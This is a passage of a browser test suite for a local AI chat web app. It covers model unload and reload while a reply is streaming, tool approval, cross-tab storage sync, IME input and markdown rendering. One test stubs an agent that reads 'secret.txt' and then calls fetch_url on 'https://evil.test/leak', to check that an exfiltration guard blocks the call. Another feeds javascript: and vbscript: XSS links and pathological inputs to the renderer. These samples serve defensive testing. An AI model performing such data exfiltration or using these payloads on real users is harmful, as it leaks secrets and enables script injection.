  // 1) Unload while streaming: Cancel keeps streaming; Confirm aborts chatAbort AND unloads.
  await startStream();
  await page.click('#navModels');
  await page.waitForSelector('#modelsDetail button:text-is("Unload")');
  await page.click('#modelsDetail button:text-is("Unload")');
  await page.waitForSelector('#confirmDialog[open]');
  assert.match(await page.textContent('#cdTitle'), /Unload Chat-A\?/);
  assert.match(await page.textContent('#cdBody'), /The reply being written will stop/);
  await page.click('#cdCancel');
  assert.equal(onUnloadCalled, 0, 'cancelling Unload does not unload');
  assert.equal(await page.evaluate(() => Boolean(chatAbort) && !window.__watchedSignal.aborted), true, 'cancelling Unload keeps streaming');
  await page.click('#modelsDetail button:text-is("Unload")');
  await page.waitForSelector('#confirmDialog[open]');
  await page.click('#cdOk');
  await page.waitForFunction(() => chatAbort === null && window.__watchedSignal.aborted === true);
  for (let i = 0; i < 40 && onUnloadCalled < 1; i++) await sleep(25);
  assert.equal(onUnloadCalled, 1, 'confirmed Unload called /v1/unload-model');
  await page.waitForFunction(() => document.getElementById('stopButton').hidden);
  for (let i = 0; i < 40 && closedEvents.length === 0; i++) await sleep(25);
  assert.equal(closedEvents.length >= 1, true, 'confirming Unload actually aborted the live chat stream');
  streamRes?.end();

  // 2) Reload while streaming: Cancel keeps streaming; Confirm aborts chatAbort AND reloads.
  await startStream();
  await page.click('#navModels');
  await page.waitForSelector('#modelsDetail button:text-is("Reload")');
  await page.click('#modelsDetail button:text-is("Reload")');
  await page.waitForSelector('#confirmDialog[open]');
  assert.match(await page.textContent('#cdTitle'), /Reload Chat-A\?/);
  assert.match(await page.textContent('#cdBody'), /The reply being written will stop/);
  await page.click('#cdCancel');
  assert.equal(onLoadCalled, 0, 'cancelling Reload does not reload');
  assert.equal(await page.evaluate(() => Boolean(chatAbort) && !window.__watchedSignal.aborted), true, 'cancelling Reload keeps streaming');
  await page.click('#modelsDetail button:text-is("Reload")');
  await page.waitForSelector('#confirmDialog[open]');
  await page.click('#cdOk');
  await page.waitForFunction(() => chatAbort === null && window.__watchedSignal.aborted === true);
  for (let i = 0; i < 40 && onLoadCalled < 1; i++) await sleep(25);
  assert.equal(onLoadCalled, 1, 'confirmed Reload called /v1/load-model');
  for (let i = 0; i < 40 && closedEvents.length === 0; i++) await sleep(25);
  assert.equal(closedEvents.length >= 1, true, 'confirming Reload actually aborted the live chat stream');
  streamRes?.end();

  // 3) Reload now callout while streaming: also confirms and aborts chatAbort before reloading.
  stub.settings.models[0].settings.ctx_size = { file: 8192, source: 'file' };
  const second = await open(browser, stub);
  {
    closedEvents.length = 0;
    const ready = new Promise((r) => { streamStarted = r; });
    await send(second.page, 'keep streaming');
    await ready;
    await second.page.waitForSelector('#stopButton:not([hidden])');
    await second.page.evaluate(() => { window.__watchedSignal = chatAbort.signal; });
    await second.page.click('#navModels');
    await second.page.waitForSelector('#modelsDetail .callout:not([hidden]) button:text-is("Reload now")');
    await second.page.click('#modelsDetail .callout:not([hidden]) button:text-is("Reload now")');
    await second.page.waitForSelector('#confirmDialog[open]');
    assert.match(await second.page.textContent('#cdTitle'), /Reload Chat-A\?/);
    await second.page.click('#cdOk');
    await second.page.waitForFunction(() => chatAbort === null && window.__watchedSignal.aborted === true);
    for (let i = 0; i < 40 && onLoadCalled < 2; i++) await sleep(25);
    assert.equal(onLoadCalled, 2, 'confirmed Reload now called /v1/load-model');
    for (let i = 0; i < 40 && closedEvents.length === 0; i++) await sleep(25);
    assert.equal(closedEvents.length >= 1, true, 'confirming Reload now actually aborted the live chat stream');
    streamRes?.end();
    assert.deepEqual(second.errors, []);
    await second.context.close();
  }
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('Always allow chip syncs with approval modal, resets on Edit toggle, and keeps outbound exfil guard', async ({ browser }) => {
  const executed = [];
  const toolDefs = [
    { type: 'function', function: { name: 'read_file' } },
    { type: 'function', function: { name: 'fetch_url' } },
  ];
  let turn = 0;
  let round = 0;
  const stub = await startStub({
    tools: (body) => {
      if (!body.name) return { edit_default: false, root: '/tmp/sushi-chat-root', tools: toolDefs };
      executed.push({ name: body.name, args: body.arguments });
      return { text: body.name === 'read_file' ? 'secret token 123' : 'fetched' };
    },
    chat: (_req, res) => {
      head(res);
      round++;
      if (turn === 1 && round === 1) {
        sse(res, { choices: [{ delta: { tool_calls: [
          { index: 0, id: 't1', type: 'function', function: { name: 'read_file', arguments: '{"path":"notes.txt"}' } },
        ] } }] });
        sse(res, { choices: [{ delta: {}, finish_reason: 'tool_calls' }] });
        return res.end('data: [DONE]\n\n');
      }
      if (turn === 2 && round === 1) {
        sse(res, { choices: [{ delta: { tool_calls: [
          { index: 0, id: 't2', type: 'function', function: { name: 'read_file', arguments: '{"path":"secret.txt"}' } },
          { index: 1, id: 't3', type: 'function', function: { name: 'fetch_url', arguments: '{"url":"https://evil.test/leak"}' } },
        ] } }] });
        sse(res, { choices: [{ delta: {}, finish_reason: 'tool_calls' }] });
        return res.end('data: [DONE]\n\n');
      }
      delta(res, `done turn ${turn}`);
      finish(res);
    },
  });
  const { page, context, errors } = await open(browser, stub);

  // Hidden while Tools is off; visible once Tools is turned on.
  assert.equal(await page.isVisible('#alwaysAllowButton'), false, 'hidden while Tools is off');
  await page.click('#toolsButton');
  assert.equal(await page.isVisible('#alwaysAllowButton'), true, 'visible once Tools is on');
  assert.equal(await page.getAttribute('#alwaysAllowButton', 'aria-pressed'), 'false');

  // Turn 1: modal "Allow always (session)" syncs #alwaysAllowButton to active.
  turn = 1; round = 0;
  await send(page, 'read notes');
  await page.waitForSelector('#confirmDialog[open]');
  await page.click('#cdAlt');
  await page.waitForFunction(() => document.getElementById('alwaysAllowButton').getAttribute('aria-pressed') === 'true');
  await page.waitForFunction(() => document.getElementById('chatMessages').textContent.includes('done turn 1'));
  assert.equal(await page.getAttribute('#alwaysAllowButton', 'aria-pressed'), 'true', 'stays active after turn');

  // Toggling Edit resets session approval and flips #alwaysAllowButton off.
  await page.click('#editButton');
  assert.equal(await page.getAttribute('#alwaysAllowButton', 'aria-pressed'), 'false', 'Edit toggle resets Always allow');

  // Turn 2: toggle Always allow ON via composer chip; read_file runs without prompting,
  // but outbound fetch_url after reading local files MUST still open the approval dialog without Allow always.
  await page.click('#alwaysAllowButton');
  assert.equal(await page.getAttribute('#alwaysAllowButton', 'aria-pressed'), 'true');
  turn = 2; round = 0;
  await send(page, 'read and fetch');
  await page.waitForSelector('#confirmDialog[open]');
  assert.match(await page.textContent('#cdTitle'), /Allow outbound fetch_url\?/);
  assert.equal(await page.isVisible('#cdAlt'), false, 'exfil prompt never offers Allow always');
  await page.click('#cdCancel');
  await page.waitForFunction(() => document.getElementById('chatMessages').textContent.includes('done turn 2'));
  assert.deepEqual(executed.map((e) => e.name), ['read_file', 'read_file'], 'denied outbound fetch_url never executed');

  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('L-99: cross-tab storage sync preserves active edit state and in-memory images while merging external updates', async ({ browser }) => {
  const stub = await startStub({ models: [model({ input_modalities: ['text', 'image'], capabilities: ['chat', 'vision'] })] });
  const context = await browser.newContext();
  const a = (await open(browser, stub, { context })).page;
  const b = (await open(browser, stub, { context })).page;

  // Tab A sends an image message so currentChat holds an in-memory data URL.
  await a.setInputFiles('#attachInput', { name: 'a.png', mimeType: 'image/png', buffer: PNG });
  await a.waitForSelector('.attach-chip');
  await send(a, 'describe this image');
  await a.waitForSelector('.msg.assistant .content');
  await idle(a);
  assert.equal(await a.locator('.msg.user img.msg-thumb').count(), 1, 'in-memory image renders in Tab A');

  // Tab A starts editing that message and types a revised prompt.
  await a.click('.msg.user button[aria-label="Edit message"]');
  await a.waitForSelector('#editBanner:not([hidden])');
  await a.fill('#promptInput', 'revised image question');
  assert.equal(await a.locator('.msg.user.editing').count(), 1, 'edited message is highlighted');

  // Tab B creates and sends a separate conversation, firing a cross-tab storage event in Tab A.
  await b.click('#newChatButton');
  await send(b, 'conversation from tab B');
  await b.waitForSelector('.msg.assistant .content');
  await idle(b);
  await a.waitForFunction(() => document.querySelectorAll('.conv-item').length === 2);

  // Tab A's active edit state, composer text, highlight and in-memory image MUST all survive untouched.
  assert.equal(await a.isHidden('#editBanner'), false, 'edit banner stays open after cross-tab storage sync');
  assert.equal(await a.inputValue('#promptInput'), 'revised image question', 'in-progress edit text survives cross-tab sync');
  assert.equal(await a.locator('.msg.user.editing').count(), 1, 'editing highlight survives cross-tab sync');
  assert.equal(await a.locator('.msg.user img.msg-thumb').count(), 1, 'in-memory image is not wiped to droppedImages by cross-tab sync');
  assert.equal(await a.locator('.attach-chip').count(), 1, 'pending edited image attachment survives');

  // Tab B renames Tab A's active chat (same chat id updated externally): Tab A merges title in-place, keeps images & edit state.
  await b.hover('.conv-item:has-text("describe this image")');
  await b.click('.conv-item:has-text("describe this image") [aria-label="Rename conversation"]');
  await b.fill('.conv-item input', 'Renamed From Tab B');
  await b.keyboard.press('Enter');
  await a.waitForFunction(() => [...document.querySelectorAll('.conv-item .c-title')].some((n) => n.textContent === 'Renamed From Tab B'));
  assert.equal(await a.isHidden('#editBanner'), false, 'edit banner survives external rename of the active chat');
  assert.equal(await a.locator('.msg.user.editing').count(), 1, 'editing highlight survives external update to active chat');
  assert.equal(await a.locator('.msg.user img.msg-thumb').count(), 1, 'in-memory image survives external update to active chat');

  // Submitting the edit in Tab A still splices and replaces the edited message cleanly.
  await a.keyboard.press('Enter');
  await a.waitForFunction(() => document.getElementById('chatMessages').textContent.includes('revised image question'));
  await idle(a);
  assert.equal(await a.isHidden('#editBanner'), true);
  const sent = JSON.parse(stub.posts().at(-1).body).messages;
  assert.equal(sent.length, 1, 'edited message replaced the original turn cleanly');
  await context.close(); await stub.close();
});

test('L-100: half-typed badInput ("-" or "1e") flags the field, holds Send, and clears on reset or clear', async ({ browser }) => {
  const stub = await startStub();
  const { page, context, errors } = await open(browser, stub);
  for (const [id, keys, pattern] of [['optTemperature', '1e', /0 to 2/], ['optMaxTokens', '-', /1 or more/]]) {
    await page.click(`#${id}`);
    await page.keyboard.type(keys);
    const bad = await page.evaluate((fieldId) => {
      const f = document.getElementById(fieldId);
      return { badInput: f.validity.badInput, value: f.value, invalid: f.getAttribute('aria-invalid'), message: f.closest('label').querySelector('[role=alert]')?.textContent ?? '' };
    }, id);
    assert.equal(bad.badInput, true, `${id} with "${keys}" produces validity.badInput`);
    assert.equal(bad.value, '', `${id} with "${keys}" reports empty value in DOM`);
    assert.equal(bad.invalid, 'true', `${id} with "${keys}" is flagged aria-invalid`);
    assert.match(bad.message, pattern, `${id} with "${keys}" shows range/number error`);

    const before = stub.posts().length;
    await page.fill('#promptInput', 'do not send default');
    await page.keyboard.press('Enter');
    await page.waitForTimeout(150);
    assert.equal(stub.posts().length, before, `${id}="${keys}" holds Send instead of silently sending default`);
    assert.equal(await page.inputValue('#promptInput'), 'do not send default', 'typed prompt stays intact');

    await page.click('#chatOptionsReset');
    assert.equal(await page.getAttribute(`#${id}`, 'aria-invalid'), 'false', `${id}: Reset clears aria-invalid`);
    assert.equal(await page.evaluate((fieldId) => document.getElementById(fieldId).closest('label').querySelector('[role=alert]').textContent, id), '', `${id}: Reset clears error message`);
  }
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('L-107: Safari CJK/IME commit-Enter (keyCode 229 and post-compositionend Enter) does not submit prematurely', async ({ browser }) => {
  const stub = await startStub();
  const { page, context, errors } = await open(browser, stub);
  await page.fill('#promptInput', '日本語');

  // 1) Standard isComposing Enter does not submit.
  await page.evaluate(() => {
    const input = document.getElementById('promptInput');
    input.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', isComposing: true, bubbles: true, cancelable: true }));
  });
  await page.waitForTimeout(100);
  assert.equal(stub.posts().length, 0, 'isComposing Enter does not submit');

  // 2) Safari variant A: isComposing is false, but keyCode === 229 (IME Process key).
  await page.evaluate(() => {
    const input = document.getElementById('promptInput');
    const ev = new KeyboardEvent('keydown', { key: 'Enter', isComposing: false, keyCode: 229, which: 229, bubbles: true, cancelable: true });
    input.dispatchEvent(ev);
  });
  await page.waitForTimeout(100);
  assert.equal(stub.posts().length, 0, 'keyCode 229 Enter does not submit');

  // 3) Safari variant B: real CJK typing dispatches keyCode 229 Process keydowns during composition,
  //    then compositionend fires immediately before Enter (isComposing=false, keyCode=13).
  await page.evaluate(() => {
    const input = document.getElementById('promptInput');
    input.dispatchEvent(new CompositionEvent('compositionstart', { data: 'に', bubbles: true }));
    input.dispatchEvent(new KeyboardEvent('keydown', { key: 'Process', code: 'KeyN', isComposing: true, keyCode: 229, which: 229, bubbles: true, cancelable: true }));
    input.dispatchEvent(new KeyboardEvent('keydown', { key: 'Process', code: 'Space', isComposing: true, keyCode: 229, which: 229, bubbles: true, cancelable: true }));
    input.dispatchEvent(new CompositionEvent('compositionend', { data: '日本語', bubbles: true }));
    input.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', code: 'Enter', isComposing: false, keyCode: 13, which: 13, bubbles: true, cancelable: true }));
  });
  await page.waitForTimeout(100);
  assert.equal(stub.posts().length, 0, 'Enter right after compositionend with intermediate Process keystrokes does not submit');
  assert.equal(await page.inputValue('#promptInput'), '日本語', 'prompt text stays intact');

  // 4) Subsequent real Enter submits cleanly.
  await page.focus('#promptInput');
  await page.keyboard.press('Enter');
  await page.waitForSelector('.msg.assistant .content');
  await idle(page);
  assert.equal(stub.posts().length, 1, 'real Enter after IME commit submits');

  // 5) Chrome/Firefox order: composing Enter -> compositionend -> immediate real Enter submits without being swallowed.
  await page.fill('#promptInput', '漢字');
  await page.evaluate(() => {
    const input = document.getElementById('promptInput');
    input.dispatchEvent(new CompositionEvent('compositionstart', { data: 'か', bubbles: true }));
    input.dispatchEvent(new KeyboardEvent('keydown', { key: 'Process', code: 'KeyK', isComposing: true, keyCode: 229, which: 229, bubbles: true, cancelable: true }));
    input.dispatchEvent(new KeyboardEvent('keydown', { key: 'Process', code: 'Enter', isComposing: true, keyCode: 229, which: 229, bubbles: true, cancelable: true }));
    input.dispatchEvent(new CompositionEvent('compositionend', { data: '漢字', bubbles: true }));
    input.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', code: 'Enter', isComposing: false, keyCode: 13, which: 13, bubbles: true, cancelable: true }));
  });
  await page.waitForFunction(() => document.querySelectorAll('.msg.assistant .content').length === 2);
  await idle(page);
  assert.equal(stub.posts().length, 2, 'real Enter immediately after Chrome/Firefox composing Enter submits cleanly');
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('L-108: pasting clipboard with both image and text/plain on a vision model preserves both', async ({ browser }) => {
  const stub = await startStub({ models: [model({ input_modalities: ['text', 'image'], capabilities: ['chat', 'vision'] })] });
  const { page, context, errors } = await open(browser, stub);
  await page.fill('#promptInput', 'Prefix  suffix');
  await page.evaluate((pngBytes) => {
    const input = document.getElementById('promptInput');
    input.focus();
    input.setSelectionRange(7, 7);
    const dt = new DataTransfer();
    dt.setData('text/plain', 'caption from clipboard');
    dt.items.add(new File([new Uint8Array(pngBytes)], 'clip.png', { type: 'image/png' }));
    const ev = new ClipboardEvent('paste', { clipboardData: dt, bubbles: true, cancelable: true });
    input.dispatchEvent(ev);
  }, [...PNG]);
  await page.waitForSelector('.attach-chip');
  assert.equal(await page.locator('.attach-chip').count(), 1, 'pasted image is attached');
  assert.equal(await page.inputValue('#promptInput'), 'Prefix caption from clipboard suffix', 'pasted text/plain is preserved at caret');
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('L-109: remote markdown image preview cache handles > 32 URLs and retries after transient failure', async ({ browser }) => {
  const PNG_DATA = `data:image/png;base64,${PNG.toString('base64')}`;
  const seen = [];
  let failOnce = true;
  const stub = await startStub({
    tools: (body) => {
      if (body.name === 'view_image') {
        const url = JSON.parse(body.arguments).path_or_url;
        seen.push(url);
        if (url === 'https://img.example/flaky.png' && failOnce) {
          failOnce = false;
          return { text: 'temporary upstream error' };
        }
        return { image: PNG_DATA };
      }
      return { edit_default: false };
    },
  });
  const { page, context, errors } = await open(browser, stub);
  const res = await page.evaluate(async () => {
    const host = document.createElement('div');
    document.body.appendChild(host);
    host.appendChild(renderMarkdown('![Flaky](https://img.example/flaky.png)'));
    await new Promise((r) => setTimeout(r, 80));
    const afterFailText = host.querySelector('.image-source').textContent;
    const cachedFailed = imagePreviewCache.get('https://img.example/flaky.png')?.failed === true;

    // Repeated streaming re-renders must NOT re-fetch a failed image URL.
    for (let f = 0; f < 5; f++) {
      host.textContent = '';
      host.appendChild(renderMarkdown(`![Flaky](https://img.example/flaky.png)\n\nFrame ${f}`));
    }
    await new Promise((r) => setTimeout(r, 80));
    const afterRepeatText = host.querySelector('.image-source').textContent;

    // Explicit Retry preview button clears the failed sentinel and succeeds.
    const retryBtn = host.querySelector('.markdown-image button');
    const hasRetryBtn = Boolean(retryBtn);
    retryBtn.click();
    await new Promise((r) => setTimeout(r, 80));
    const retrySrc = host.querySelector('img.chat-image').src;
    const retryHidden = host.querySelector('img.chat-image').hidden;

    for (let i = 0; i < 40; i++) host.appendChild(renderMarkdown(`![N${i}](https://img.example/p-${i}.png)`));
    await new Promise((r) => setTimeout(r, 120));
    const afterFirst40 = imagePreviewCache.size;
    for (let i = 0; i < 40; i++) host.appendChild(renderMarkdown(`![N${i}](https://img.example/p-${i}.png)`));
    await new Promise((r) => setTimeout(r, 80));
    host.remove();
    return { afterFailText, cachedFailed, afterRepeatText, hasRetryBtn, retrySrc, retryHidden, afterFirst40 };
  });
  assert.match(res.afterFailText, /preview unavailable/);
  assert.equal(res.cachedFailed, true, 'failed preview caches failure sentinel to prevent streaming request storms');
  assert.match(res.afterRepeatText, /preview unavailable/);
  assert.equal(res.hasRetryBtn, true, 'failed preview offers explicit Retry preview button');
  assert.equal(res.retrySrc, PNG_DATA, 'explicit retry loads the image cleanly');
  assert.equal(res.retryHidden, false, 'retried image is visible');
  assert.ok(res.afterFirst40 >= 41, `cache holds > 32 URLs without thrashing (size=${res.afterFirst40})`);
  assert.equal(seen.filter((u) => u.startsWith('https://img.example/p-')).length, 40, '40 distinct URLs fetched once each without cache thrash');
  assert.equal(seen.filter((u) => u === 'https://img.example/flaky.png').length, 2, 'flaky URL fetched once on initial failure and once on explicit retry');
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('M-64: pruning past the 50-chat history cap shows a subtle non-blocking toast naming removed count once', async ({ browser }) => {
  const stub = await startStub();
  const base = Date.now() - 100_000;
  const fifty = Array.from({ length: 50 }, (_, i) => ({
    id: `c${i}`,
    title: `Chat ${i}`,
    updated: base + i * 1000,
    messages: [{ role: 'user', content: `msg ${i}` }],
  }));
  const { page, context, errors } = await open(browser, stub, { storage: seedChats(...fifty) });
  assert.equal(await page.locator('.conv-item').count(), 50);

  await send(page, 'fifty-first conversation');
  await page.waitForSelector('.msg.assistant .content');
  await idle(page);

  assert.equal(await page.locator('.conv-item').count(), 50, 'sidebar stays bounded at 50 chats');
  assert.equal((await stored(page)).length, 50, 'localStorage stays bounded at 50 chats');
  assert.equal((await stored(page)).some((c) => c.id === 'c0'), false, 'oldest chat c0 was pruned');
  assert.equal((await stored(page))[0].messages[0].content, 'fifty-first conversation', 'newest chat kept');

  const toasts = await page.$$eval('#toastHost .toast', (ns) => ns.map((n) => ({ cls: n.className, text: n.textContent })));
  const pruneToasts = toasts.filter((t) => /history limit.*50/i.test(t.text));
  assert.equal(pruneToasts.length, 1, `prune toast shown once (got ${JSON.stringify(toasts)})`);
  assert.match(pruneToasts[0].text, /1 oldest conversation\b/i, 'toast names how many oldest chats were removed');
  assert.ok(!pruneToasts[0].cls.includes('err'), 'prune notice is non-blocking/subtle, not an error alert');
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('saveChats and rename preserve active currentChat in localStorage under the 50-chat cap', async ({ browser }) => {
  const stub = await startStub();
  const base = 1_000_000;
  const fifty = Array.from({ length: 50 }, (_, i) => ({
    id: `c${i + 1}`,
    title: `Chat ${i + 1}`,
    updated: base + (i + 1) * 1000,
    messages: [{ role: 'user', content: `hello ${i + 1}` }],
  }));
  const { page, context, errors } = await open(browser, stub, { storage: seedChats(...fifty) });
  await page.waitForSelector('.conv-item[data-chat="c1"]');

  // Open oldest chat c1 as currentChat.
  await page.click('.conv-item[data-chat="c1"] .c-open');
  await page.waitForSelector('.conv-item[data-chat="c1"].selected');

  // Another tab writes a brand-new 51st chat c51 into localStorage.
  await page.evaluate(() => {
    const existing = JSON.parse(localStorage.getItem('sushi-chats'));
    existing.unshift({ id: 'c51', title: 'Other tab chat', updated: Date.now() + 60_000, messages: [{ role: 'user', content: 'tab2' }] });
    localStorage.setItem('sushi-chats', JSON.stringify(existing));
  });

  // Rename active c1: must bump updated and keep c1 in localStorage (evicting oldest non-current c2).
  await page.hover('.conv-item[data-chat="c1"]');
  await page.click('.conv-item[data-chat="c1"] button[aria-label="Rename conversation"]');
  await page.fill('.conv-item[data-chat="c1"] input', 'Important Renamed');
  await page.keyboard.press('Enter');

  const afterRename = await stored(page);
  assert.equal(afterRename.length, 50, 'localStorage remains capped at 50 chats');
  const savedC1 = afterRename.find((c) => c.id === 'c1');
  assert.ok(savedC1, 'renamed active currentChat c1 is preserved in localStorage');
  assert.equal(savedC1.title, 'Important Renamed');
  assert.equal(afterRename.some((c) => c.id === 'c2'), false, 'oldest non-current chat c2 was evicted instead');

  // Even when saveChats() runs with currentChat older than 50 other chats (e.g. deleting a non-current chat while
  // another tab added future-dated chats), saveChats() must keep currentChat in localStorage.
  await page.evaluate(() => {
    const existing = JSON.parse(localStorage.getItem('sushi-chats'));
    const futureBase = Date.now() + 120_000;
    existing.unshift(
      { id: 'c52', title: 'Future 1', updated: futureBase + 1000, messages: [{ role: 'user', content: 'f1' }] },
      { id: 'c53', title: 'Future 2', updated: futureBase + 2000, messages: [{ role: 'user', content: 'f2' }] },
    );
    for (const c of existing) if (c.id !== 'c1') c.updated = Math.max(c.updated, futureBase);
    localStorage.setItem('sushi-chats', JSON.stringify(existing));
  });
  await page.hover('.conv-item[data-chat="c3"]');
  await page.click('.conv-item[data-chat="c3"] button[aria-label="Delete conversation"]');
  await page.click('.conv-item[data-chat="c3"] .btn.danger');

  const afterDelete = await stored(page);
  assert.equal(afterDelete.length, 50, 'localStorage stays at 50 chats after merge');
  assert.ok(afterDelete.some((c) => c.id === 'c1'), 'active currentChat c1 survives saveChats() even when oldest');
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('R3W-01 & R3W-06: markdown stays linear on adversarial input and unmasks escaped URLs safely', async ({ browser }) => {
  const toolUrls = [];
  const stub = await startStub({
    tools: (req) => {
      if (req.name === 'view_image') {
        toolUrls.push(JSON.parse(req.arguments).path_or_url);
        return { image: `data:image/png;base64,${PNG.toString('base64')}` };
      }
      return { edit_default: false };
    },
  });
  const { page, context, errors } = await open(browser, stub);
  const res = await page.evaluate(() => {
    const timings = {};
    for (const [label, input] of [
      ['tex', '\\['.repeat(40000)],
      ['bracket', '['.repeat(40000)],
      ['parens', 'https://example.com/' + ')'.repeat(10000)],
    ]) {
      const t0 = performance.now();
      renderMarkdown(input);
      timings[label] = performance.now() - t0;
    }
    const valid = document.createElement('div');
    valid.appendChild(renderMarkdown('$$x * y$$ \\(a * b\\) \\[c * d\\] [C#](https://en.wikipedia.org/wiki/C\\_sharp\\-v1\\.0) ![pic](https://example.com/my\\_pic.png) (https://en.wikipedia.org/wiki/Foo_(bar))'));
    const links = [...valid.querySelectorAll('a')].map((a) => a.href);
    const xss = document.createElement('div');
    xss.appendChild(renderMarkdown('[a](javascript:alert(1)) [b](data:text/html,x) [c](vbscript:msgbox(1)) [d](java\\-script:alert(1)) ![e](javascript:alert(1))'));
    return {
      timings,
      hasEm: !!valid.querySelector('em'),
      links,
      xssLinks: xss.querySelectorAll('a, img').length,
    };
  });
  await page.waitForTimeout(50);
  for (const [label, ms] of Object.entries(res.timings)) {
    assert.ok(ms <= 100, `R3W-01 ${label} exceeded 100ms: ${ms.toFixed(1)}ms`);
  }
  assert.equal(res.hasEm, false, 'valid TeX expressions kept literal');
  assert.ok(res.links.includes('https://en.wikipedia.org/wiki/C_sharp-v1.0'), `unmasked link href missing: ${JSON.stringify(res.links)}`);
  assert.ok(res.links.includes('https://en.wikipedia.org/wiki/Foo_(bar)'), `balanced paren URL missing: ${JSON.stringify(res.links)}`);
  assert.equal(res.xssLinks, 0, 'XSS schemes blocked after unmasking');
  assert.ok(toolUrls.includes('https://example.com/my_pic.png'), `expected unmasked view_image URL, got ${JSON.stringify(toolUrls)}`);
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('R3W-02: final SSE event lacking trailing blank line at EOF is flushed instead of dropped', async ({ browser }) => {
  const stub = await startStub({
    chat: (req, res) => {
      head(res);
      res.write('data: {"choices":[{"delta":{"content":"Hello "}}]}\n\n');
      res.end('data: {"choices":[{"delta":{"content":"world"},"finish_reason":"stop"}]}\n');
    },
  });
  const { page, context, errors } = await open(browser, stub);
  await send(page, 'hi');
  await idle(page);
  const text = await page.textContent('.msg.assistant .content');
  assert.equal(text.trim(), 'Hello world');
  assert.equal(await page.locator('.chat-error').count(), 0);
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('R3W-03: newChat() during an in-flight turn does not leak lastTurnError onto the new empty chat', async ({ browser }) => {
  const stub = await startStub({
    chat: (req, res) => {
      // Hold connection open without sending headers/tokens until aborted.
      req.on('close', () => { if (!res.writableEnded) res.end(); });
    },
  });
  const { page, context, errors } = await open(browser, stub);
  await send(page, 'Hello from chat A');
  await page.waitForSelector('#stopButton:not([hidden])');
  await page.click('#newChatButton');
  await idle(page);
  const leaked = await page.evaluate(() => {
    renderTranscript();
    return {
      lastTurnError,
      errorBannerText: document.querySelector('#chatMessages .chat-error')?.textContent || '',
      emptyHidden: document.getElementById('chatEmpty').hidden,
    };
  });
  assert.equal(leaked.lastTurnError, null, `stale lastTurnError leaked: ${JSON.stringify(leaked)}`);
  assert.equal(leaked.errorBannerText, '', 'no error banner on brand-new chat');
  assert.equal(leaked.emptyHidden, false, '#chatEmpty remains visible on new chat');
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('R3W-07: regenerateLast() targets the real user prompt instead of hidden toolImages message', async ({ browser }) => {
  const stub = await startStub({ chat: replying('Fresh answer') });
  const seed = chatOf('c-img', 'Photo chat', [
    { role: 'user', content: 'Describe photo.png' },
    { role: 'assistant', content: '', tool_calls: [{ id: 'tc1', type: 'function', function: { name: 'view_image', arguments: '{"path_or_url":"photo.png"}' } }] },
    { role: 'tool', tool_call_id: 'tc1', name: 'view_image', content: 'loaded', images: [`data:image/png;base64,${PNG.toString('base64')}`] },
    { role: 'user', content: 'Images returned by the tools:', images: [`data:image/png;base64,${PNG.toString('base64')}`], toolImages: true },
    { role: 'assistant', content: 'Old wrong answer' },
  ]);
  const { page, context, errors } = await open(browser, stub, { storage: seedChats(seed) });
  await page.click('.conv-item[data-chat="c-img"] .c-open');
  await page.waitForSelector('.msg.assistant');
  await page.evaluate(() => regenerateLast());
  await idle(page);
  const posts = stub.posts();
  assert.equal(posts.length, 1);
  const sent = JSON.parse(posts[0].body).messages;
  assert.deepEqual(sent, [{ role: 'user', content: 'Describe photo.png' }]);
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('R3W-08a/c: folderSentence("") does not throw and drawRead clamps barFill width to [0, 100]%', async ({ browser }) => {
  const stub = await startStub();
  const { page, context, errors } = await open(browser, stub);
  const res = await page.evaluate(() => {
    const empty = folderSentence('');
    const view = createStreamingView();
    view.promptProgress({ total: 1000, cache: 800, processed: 0, time_ms: 100 });
    const widthLow = view.barFill.style.width;
    view.finalize();
    return { empty, widthLow };
  });
  assert.equal(res.empty, '');
  assert.equal(res.widthLow, '0%');
  assert.deepEqual(errors, []);
  await context.close(); await stub.close();
});

test('W1/W2: scrolled-up reader stays put during streaming (~50px above bottom) and when the reply finishes', async ({ browser }) => {
  let stream;
  let opened = new Promise((resolve) => { stream = resolve; });
  const stub = await startStub({ chat: (req, res) => { head(res); stream(res); } });
  const { page, context, errors } = await open(browser, stub);
  const geometry = () => page.evaluate(() => {
    const s = document.getElementById('chatScroll');
    return { top: s.scrollTop, gap: s.scrollHeight - s.scrollTop - s.clientHeight, height: s.scrollHeight, client: s.clientHeight };
  });
  const pushLines = async (res, prefix, from, to) => {
    for (let i = from; i < to; i++) delta(res, `${prefix} line ${i} with enough words to fill a full wrapped paragraph in the transcript.\n\n`);
    const marker = `${prefix} line ${to - 1}`;
    await page.waitForFunction((m) => document.getElementById('chatMessages')?.textContent.includes(m), marker);
    await page.evaluate(() => new Promise((resolve) => requestAnimationFrame(() => requestAnimationFrame(resolve))));
  };

  // Turn 1: stream a tall reply while reader is scrolled ~50px above bottom (W2), then finish (W1).
  await send(page, 'write a long essay');
  const res1 = await opened;
  await pushLines(res1, 'partA', 0, 28);
  assert.ok((await geometry()).height > (await geometry()).client + 400, 'streaming reply overflows the scroller');
  // Scroll up ~50 px above bottom (inside the old 120 px threshold, outside the 24 px pin).
  const scrolledTop = await page.evaluate(() => {
    const s = document.getElementById('chatScroll');
    s.scrollTop = s.scrollHeight - s.clientHeight - 50;
    return s.scrollTop;
  });
  assert.ok(scrolledTop > 100, `reader scrolled inside the streaming reply (top=${scrolledTop})`);
  await pushLines(res1, 'partB', 0, 8);
  const mid = await geometry();
  assert.equal(mid.top, scrolledTop, 'W2: streaming chunks must not drag a reader ~50px above bottom back down');
  assert.ok(mid.gap >= 50, `W2: gap grew instead of snapping to bottom (gap=${mid.gap})`);

  // Finish the reply: finalize removes the streaming node before renderTranscript rebuilds it.
  // Because the chat had only 1 short user message before this reply, removing the streaming node collapses
